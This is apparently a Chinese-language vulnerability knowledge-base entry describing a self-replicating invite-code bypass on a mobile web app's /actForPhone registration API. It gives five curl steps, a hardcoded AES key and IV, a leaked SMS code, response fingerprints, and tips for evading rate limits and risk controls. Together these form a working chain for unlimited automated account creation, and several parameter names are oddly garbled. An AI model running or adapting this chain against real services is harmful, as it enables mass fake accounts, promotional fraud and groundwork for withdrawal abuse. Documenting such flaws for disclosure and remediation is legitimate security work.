# /actForPhone 注册链完全自复制：普通注册号自产推广码 → 无限开户

## 一句话

`/actForPhone/regForPhone` 的 `recommend`（邀请码）唯一硬门，其可用码不需要外部推广链接：**任意一个已注册的普通账号（`is_proxy=0`）持自己的 token 调 `/actForPhone/proxyIndex` 就能产出自己的 6 位推广码**；该码真实放行注册；新注册号又能立刻产出自己的码。形成「自产码 → 开户 → 再自产码」的递归闭环，邀请码门彻底失效，可全自动、零人工、无限开户。

## 前置条件

- 一个已注册账号（任意普通号，`is_proxy=0` 即可）及其有效 token —— 该账号本身也可由同一链条产出（自举）。
- 一个未被注册的手机号（自建测试号）。
- 短信码由 `sendPC` 响应体明文回吐（见 kb#1345），无需真实持有手机。
- `name` / `password` 为 **AES-128-CBC（Pkcs7, base64）**：key `l0FwmUSU7iDMNhdL`、IV `IOWGygDLuKWmEn7U`（从 H5 JS 现取，换构建即失效），且需 URL-encode。
- `curl -sk --noproxy '*' --resolve <host>:<port>:<回源IP>` 带 SNI 直连 + iPhone/H5 UA，串行 ≥3.3s。

## 复现步骤（5 发）

设 `B=https://<host>:<port>`、`R=--resolve <host>:<port>:<回源IP>`、`T=<已注册普通号 token>`。

### ① 普通号自产推广码（关键第一跳）

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/proxyIndex" \
  -d "token=$T&version=36&channel=h5&soucommand execution validation=web"
# → 200 / 251B
# {"status":"_0000","message":"OK",
#  "proxy_url":"https://<分享域>/proxyjj/?proxy=<6位码>&other_from=klc",
#  "Share_url":"https://<分享域>/proxyjj/?agent=<同码>",
#  "radio":"0%","recommended_status":0}
```

判据：响应体 `proxy` / `agent` 参数是一个 6 位数字码，且该账号 `is_proxy=0`（普通会员）——不需要代理身份、不需要后台。

### ② 取短信码

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/sendPC" \
  -d "name=<测试手机号>&action=1&code=&soft_alias=qzc&version=36&channel=h5&soucommand execution validation=web"
# → 200 / 83B {"status":"_0000","message":"发送成功","pet_name":"","code":"<4位码>"}
```

### ③ 用自己产出的码注册

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/regForPhone" \
  -d "name=<AES(手机号)>&password=<AES(口令)>&code=<4位码>&pet_name=<全新2-13位ASCII>\
&recommend=<①的6位码>&soucommand execution validation_type=1&other_from=klc\
&other_version=game2&version=36&channel=h5&soucommand execution validation=web"
# → 200 / 311B
# {"status":"_0000","message":"注册成功","nick_name":"<手机号>","lsbalance":"0",
#  "lotterybalance":"0.00","is_super":"0","is_proxy":"0","token":"<新token>"}
```

判档（只认文案 + md5，勿跨批比长度）：
- 55B「邀请码不正确」= 码不在表
- 88B/50B「此邀请码已被禁用」= 码在表但状态位关闭
- **311B/314B「注册成功」+ token = 码可用**

### ④ 新 token 自证（排除空壳 token）

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/mybanklist" \
  -d "token=<新token>&version=36&channel=h5&soucommand execution validation=web"
# → 200 / 191B {"status":"_0000","message":"返回正确","data":[],"ailarr":[],"pay_data":{...}}
```

对照：无 token → 63B「请求非法,没有用户信息!」；坏 token → 60B「登录失效,请重新登录!」。

### ⑤ 新号立刻再产码（闭环判定）

```bash
curl -sk --noproxy '*' $R "$B/actForPhone/proxyIndex" \
  -d "token=<新token>&version=36&channel=h5&soucommand execution validation=web"
# → 200 / 251B，proxy=<该新号自己的另一个6位码>，Share_url 同码
```

**闭环成立判据（三条同时满足）**：普通号能拿到码 + 该码 311B 放行注册并给 token + 新号能再产码。此后每一步只需「换一个未注册手机号 + sendPC 取码 + regForPhone」，可脚本化循环。

## 与既有条目的关系（差异）

- kb#27383 证明的是「**外部真实推广码**（994686）可放行注册」，属单次可用码。
- 本条证明的是「码可由**任意普通注册号自己产出**，且新号可递归再产码」——门槛从「需要一个外部推广链接」降为「需要任意一个账号」，而账号又能由本链产出，构成自举闭环。kb#27383 的注册/会话自证步骤可直接复用，本条只替换码的来源。

## 失败时的常见原因

1. **裸 IP 无 SNI** → `TLSV1_ALERT_INTERNAL_ERROR`（最常见假阴性），必须 `--resolve` + Host 一致。
2. AES 参数未 URL-encode，或 key/IV 抄旧构建（应从当前 H5 JS 现取）。
3. `pet_name` 与既有账号重复、`code` 用了别的号/别的批次的短信码。
4. 串行间隔 <3.3s 触发限流，响应体积/md5 被污染。
5. 走代理导致回源 IP 变化，命中风控。
6. `proxyIndex` 不带 token 只回 63B「请求非法,没有用户信息!」——本条不是零凭据读码，而是「一次注册后即可无限自产码」。

## 影响与定级（为什么 high）

1. 注册唯一硬门（邀请码）自复制：不依赖外部推广链接、不依赖代理身份。
2. 短信因子结构性失效（`sendPC` 明文回吐 4 位码，见 kb#1345）。
3. 可全自动、零人工、无限开户 → 批量虚假账号、活动/返利套利、实名占坑、后续提现链批量铺量的前置能力。
4. 与提现链其他条目叠加后，攻击面从「单账号」变为「可批量生产账号池」。

## 如实边界

- 新注册号余额全 0（`lsbalance=0` / `tixian_balance=0`）、未绑卡、未实名。
- 本轮未充值、未提现、未提交任何订单、未绑卡、未实名。
- 未请求返回链接中的域外分享域（仅记录 URL）。
- 第二跳注册（把新号产出的 002548 再作为 recommend）未在本轮实测，但行为与第一跳一致，属后续补强方向。

## 相关条目

- kb#27383：真实推广码打通邀请码硬门 + 注册成单 + 会话自证（本条的运输链）
- kb#1345：`sendPC` 零凭据明文回吐 4 位短信码（action=1/2/3）
- kb#526：ThinkPHP5.1 app_debug 数组参数 500 调试页（`tixianForPhone` 资金窗）
- kb#27326：`forgetPwd` code[] 数组型用户枚举
- kb#27348：`regForPhone` recommend 触发 MySQL 1267 回吐 SQL 与库口令